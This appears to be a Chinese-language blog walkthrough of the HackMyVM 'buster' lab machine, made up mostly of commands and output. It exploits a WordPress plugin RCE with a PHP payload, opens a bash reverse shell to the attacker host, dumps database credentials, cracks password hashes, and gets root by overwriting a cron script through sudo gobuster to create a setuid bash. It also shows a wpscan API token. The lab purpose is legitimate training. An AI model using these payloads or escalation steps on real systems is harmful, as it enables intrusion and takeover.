---
date: 2025-03-15T23:04:23+08:00
title : 'HackMyVM-buster'
categories:
  - Target Machine
tags:
  - hackmyvm
---

```text
$ nmap -p- 192.168.31.72 --min-rate 5000 -o nmapscan/ports

PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http

$ wpscan --url http://192.168.31.72/ -e cb,dbe,u,ap --api-token a5ZYRe6esIidxKMZFUDNvanXw7eH5tUobDr8jjFMmoU --random-user-agent --plugins-detection aggressive

Interesting Finding(s):

[+] Headers
 | Interesting Entry: Server: nginx/1.14.2
 | Found By: Headers (Passive Detection)
 | Confidence: 100%

[+] robots.txt found: http://192.168.31.72/robots.txt
 | Interesting Entries:
 |  - /wp-admin/
 |  - /wp-admin/admin-ajax.php
 | Found By: Robots Txt (Aggressive Detection)
 | Confidence: 100%

[+] XML-RPC seems to be enabled: http://192.168.31.72/xmlrpc.php
 | Found By: Direct Access (Aggressive Detection)
 | Confidence: 100%
 | References:
 |  - http://codex.wordpress.org/XML-RPC_Pingback_API
 |  - https://www.rapid7.com/db/modules/auxiliary/scanner/http/wordpress_ghost_scanner/
 |  - https://www.rapid7.com/db/modules/auxiliary/dos/http/wordpress_xmlrpc_dos/
 |  - https://www.rapid7.com/db/modules/auxiliary/scanner/http/wordpress_xmlrpc_login/
 |  - https://www.rapid7.com/db/modules/auxiliary/scanner/http/wordpress_pingback_access/

[+] WordPress readme found: http://192.168.31.72/readme.html
 | Found By: Direct Access (Aggressive Detection)
 | Confidence: 100%

[+] The external WP-Cron seems to be enabled: http://192.168.31.72/wp-cron.php
 | Found By: Direct Access (Aggressive Detection)
 | Confidence: 60%
 | References:
 |  - https://www.iplocation.net/defend-wordpress-from-ddos
 |  - https://github.com/wpscanteam/wpscan/issues/1299

[+] WordPress version 6.7.1 identified (Outdated, released on 2024-11-21).
 | Found By: Meta Generator (Passive Detection)
 |  - http://192.168.31.72/, Match: 'WordPress 6.7.1'
 | Confirmed By: Rss Generator (Aggressive Detection)
 |  - http://192.168.31.72/feed/, <generator>https://wordpress.org/?v=6.7.1</generator>
 |  - http://192.168.31.72/comments/feed/, <generator>https://wordpress.org/?v=6.7.1</generator>

[i] The main theme could not be detected.

[+] Enumerating All Plugins (via Aggressive Methods)
 Checking Known Locations - Time: 00:41:20 <==================================> (108912 / 108912) 100.00% Time: 00:41:20[+] Checking Plugin Versions (via Passive and Aggressive Methods)

[i] Plugin(s) Identified:

[+] akismet
 | Location: http://192.168.31.72/wp-content/plugins/akismet/
 | Last Updated: 2025-02-14T18:49:00.000Z
 | Readme: http://192.168.31.72/wp-content/plugins/akismet/readme.txt
 | [!] The version is out of date, the latest version is 5.3.7
 |
 | Found By: Known Locations (Aggressive Detection)
 |  - http://192.168.31.72/wp-content/plugins/akismet/, status: 200
 |
 | Version: 5.3.5 (100% confidence)
 | Found By: Readme - Stable Tag (Aggressive Detection)
 |  - http://192.168.31.72/wp-content/plugins/akismet/readme.txt
 | Confirmed By: Readme - ChangeLog Section (Aggressive Detection)
 |  - http://192.168.31.72/wp-content/plugins/akismet/readme.txt

[+] feed
 | Location: http://192.168.31.72/wp-content/plugins/feed/
 |
 | Found By: Known Locations (Aggressive Detection)
 |  - http://192.168.31.72/wp-content/plugins/feed/, status: 200
 |
 | The version could not be determined.

[+] wp-query-console
 | Location: http://192.168.31.72/wp-content/plugins/wp-query-console/
 | Latest Version: 1.0 (up to date)
 | Last Updated: 2018-03-16T16:03:00.000Z
 | Readme: http://192.168.31.72/wp-content/plugins/wp-query-console/README.txt
 |
 | Found By: Known Locations (Aggressive Detection)
 |  - http://192.168.31.72/wp-content/plugins/wp-query-console/, status: 403
 |
 | [!] 1 vulnerability identified:
 |
 | [!] Title: WP Query Console <= 1.0 - Unauthenticated Remote Code Execution
 |     References:
 |      - https://wpscan.com/vulnerability/f911568d-5f79-49b7-8ce4-fa0da3183214
 |      - https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2024-50498
 |      - https://www.wordfence.com/threat-intel/vulnerabilities/id/ae07ca12-e827-43f9-8cbb-275b9abbd4c3
 |
 | Version: 1.0 (80% confidence)
 | Found By: Readme - Stable Tag (Aggressive Detection)
 |  - http://192.168.31.72/wp-content/plugins/wp-query-console/README.txt

[+] Enumerating Config Backups (via Passive and Aggressive Methods)
 Checking Config Backups - Time: 00:00:03 <=========================================> (137 / 137) 100.00% Time: 00:00:03
[i] No Config Backups Found.

[+] Enumerating DB Exports (via Passive and Aggressive Methods)
 Checking DB Exports - Time: 00:00:01 <===============================================> (75 / 75) 100.00% Time: 00:00:01
[i] No DB Exports Found.

[+] Enumerating Users (via Passive and Aggressive Methods)
 Brute Forcing Author IDs - Time: 00:00:00 <==========================================> (10 / 10) 100.00% Time: 00:00:00
[i] User(s) Identified:

[+] ta0
 | Found By: Wp Json Api (Aggressive Detection)
 |  - http://192.168.31.72/wp-json/wp/v2/users/?per_page=100&page=1
 | Confirmed By:
 |  Rss Generator (Aggressive Detection)
 |  Author Id Brute Forcing - Author Pattern (Aggressive Detection)
 |  Login Error Messages (Aggressive Detection)

[+] welcome
 | Found By: Author Id Brute Forcing - Author Pattern (Aggressive Detection)
 | Confirmed By: Login Error Messages (Aggressive Detection)

[+] WPScan DB API OK
 | Plan: free
 | Requests Done (during the scan): 3
 | Requests Remaining: 21

[+] Finished: Sat Mar 15 11:47:51 2025
[+] Requests Done: 109200
[+] Cached Requests: 14
[+] Data Sent: 31.606 MB
[+] Data Received: 33.302 MB
[+] Memory used: 485.848 MB
[+] Elapsed time: 00:41:37
```

我们上网一搜素可以发现这个插件的利用脚本

```text
POST /wp-json/wqc/v1/query HTTP/1.1
Host: 192.168.31.72
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:132.0) Gecko/20100101 Firefox/132.0
Accept: */*
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Content-Type: application/json
Content-Length: 45
Origin: http://kubernetes.docker.internal
Connection: keep-alive
Priority: u=0
{"queryArgs":"phpinfo();","queryType":"post"}
```

在尝试了一个简单的反弹shell失败之后发现这里有很多禁用的函数

```text
{"queryArgs":"shell_exec('bash -c \"bash -i >& /dev/tcp/192.168.31.187/1234 0>&1\"')","queryType":"post"}


$ pwncat-cs -lp 1234
[01:52:28] Welcome to pwncat 🐈!                                                                         __main__.py:164
[01:53:10] received connection from 192.168.31.72:34894                                                       bind.py:84
[01:53:11] 192.168.31.72:34894: registered new host w/ db                                                 manager.py:957
(local) pwncat$
(remote) www-data@listen:/var/www/html/wordpress$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)

(remote) www-data@listen:/var/www/html/wordpress$ cat wp-config.php
...
define( 'DB_NAME', 'wordpress' );

/** Database username */
define( 'DB_USER', 'll104567' );

/** Database password */
define( 'DB_PASSWORD', 'thehandsomeguy' );

/** Database hostname */
define( 'DB_HOST', 'localhost' );

/** Database charset to use in creating database tables. */
define( 'DB_CHARSET', 'utf8mb4' );

/** The database collate type. Don't change this if in doubt. */
define( 'DB_COLLATE', '' );
...
```

登录到 mysql 里面

```text
MariaDB [wordpress]> select * from wp_users;
+----+------------+------------------------------------+---------------+-------------------+-----------------------+---------------------+-----------------------------------------------+-------------+--------------+
| ID | user_login | user_pass                          | user_nicename | user_email        | user_url              | user_registered     | user_activation_key                           | user_status | display_name |
+----+------------+------------------------------------+---------------+-------------------+-----------------------+---------------------+-----------------------------------------------+-------------+--------------+
|  1 | ta0        | $P$BDDc71nM67DbOVN/U50WFGII6EF6.r. | ta0           | 2814928906@qq.com | http://192.168.31.181 | 2025-01-08 03:10:43 |                                               |           0 | ta0          |
|  2 | welcome    | $P$BtP9ZghJTwDfSn1gKKc.k3mq4Vo.Ko/ | welcome       | 127.0.0.1@qq.com  |                       | 2025-01-08 04:29:28 | 1736310568:$P$B2YbhlDVF1XWIurbL11Pfoasb./0tD. |           0 | welcome      |
+----+------------+------------------------------------+---------------+-------------------+-----------------------+---------------------+-----------------------------------------------+-------------+--------------+
2 rows in set (0.000 sec)

$ john --wordlist=/usr/share/wordlists/rockyou.txt hash
104567           (?)
```

ssh登上去

```text
welcome@listen:~$ cat user.txt
29e0f786e8c90b3ce82e00de0ec7e7d3

welcome@listen:/opt$ ls -la
total 12
drwxr-xr-x  2 root root 4096 Jan  7 23:57 .
drwxr-xr-x 18 root root 4096 Jan  7 21:50 ..
-rwx------  1 root root   10 Jan  7 23:57 .test.sh
```

通过查看定时任务可以看到这里有一个 .test.sh 被不断的执行

```text
$ touch b
$ python3 -m http.server 8888

welcome@listen:/tmp$ echo 'cp /bin/bash /tmp/bash; chmod +s /tmp/bash' > b
welcome@listen:/tmp$ chmod +x b
welcome@listen:/tmp$ echo 'b' > 'a'
welcome@listen:/tmp$ sudo gobuster -u http://192.168.31.187:8888/ -w a

=====================================================
Gobuster v2.0.1              OJ Reeves (@TheColonial)
=====================================================
[+] Mode         : dir
[+] Url/Domain   : http://192.168.31.187:8888/
[+] Threads      : 10
[+] Wordlist     : a
[+] Status codes : 200,204,301,302,307,403
[+] Timeout      : 10s
=====================================================
2025/03/16 02:15:14 Starting gobuster
=====================================================
/b (Status: 200)
=====================================================
2025/03/16 02:15:14 Finished
=====================================================
welcome@listen:/tmp$ sudo gobuster -u http://192.168.31.187:8888/ -w a -n -q
/b
welcome@listen:/tmp$ sudo gobuster -u http://192.168.31.187:8888/ -w a -n -q -o /opt/.test.sh
/b

$ touch tmp/b
welcome@listen:/tmp$ sudo gobuster -u http://192.168.31.187:8888/ -w a -n -q
/tmp/b
welcome@listen:/tmp$ sudo gobuster -u http://192.168.31.187:8888/ -w a -n -q -o /opt/.test.sh
/tmp/b

welcome@listen:/tmp$ ls -la
total 1184
drwxrwxrwt  8 root    root       4096 Mar 16 02:19 .
drwxr-xr-x 18 root    root       4096 Jan  7 21:50 ..
-rw-r--r--  1 welcome welcome       6 Mar 16 02:17 a
-rwxr-xr-x  1 welcome welcome      43 Mar 16 02:14 b
-rwsr-sr-x  1 root    root    1168776 Mar 16 02:19 bash
drwxrwxrwt  2 root    root       4096 Mar 16 01:12 .font-unix
drwxrwxrwt  2 root    root       4096 Mar 16 01:12 .ICE-unix
drwx------  3 root    root       4096 Mar 16 01:12 systemd-private-814c2ec5da594d86bd88a0d507cf7962-systemd-timesyncd.service-nkFmMP
drwxrwxrwt  2 root    root       4096 Mar 16 01:12 .Test-unix
drwxrwxrwt  2 root    root       4096 Mar 16 01:12 .X11-unix
drwxrwxrwt  2 root    root       4096 Mar 16 01:12 .XIM-unix

welcome@listen:/tmp$ ./bash -p
bash-5.0# id
uid=1001(welcome) gid=1001(welcome) euid=0(root) egid=0(root) groups=0(root),1001(welcome)

bash-5.0# cat R00t_fl4g_is_HHHHerererererrererere.txt
b6a1a0de4223ba038327fc9c647701fb
```
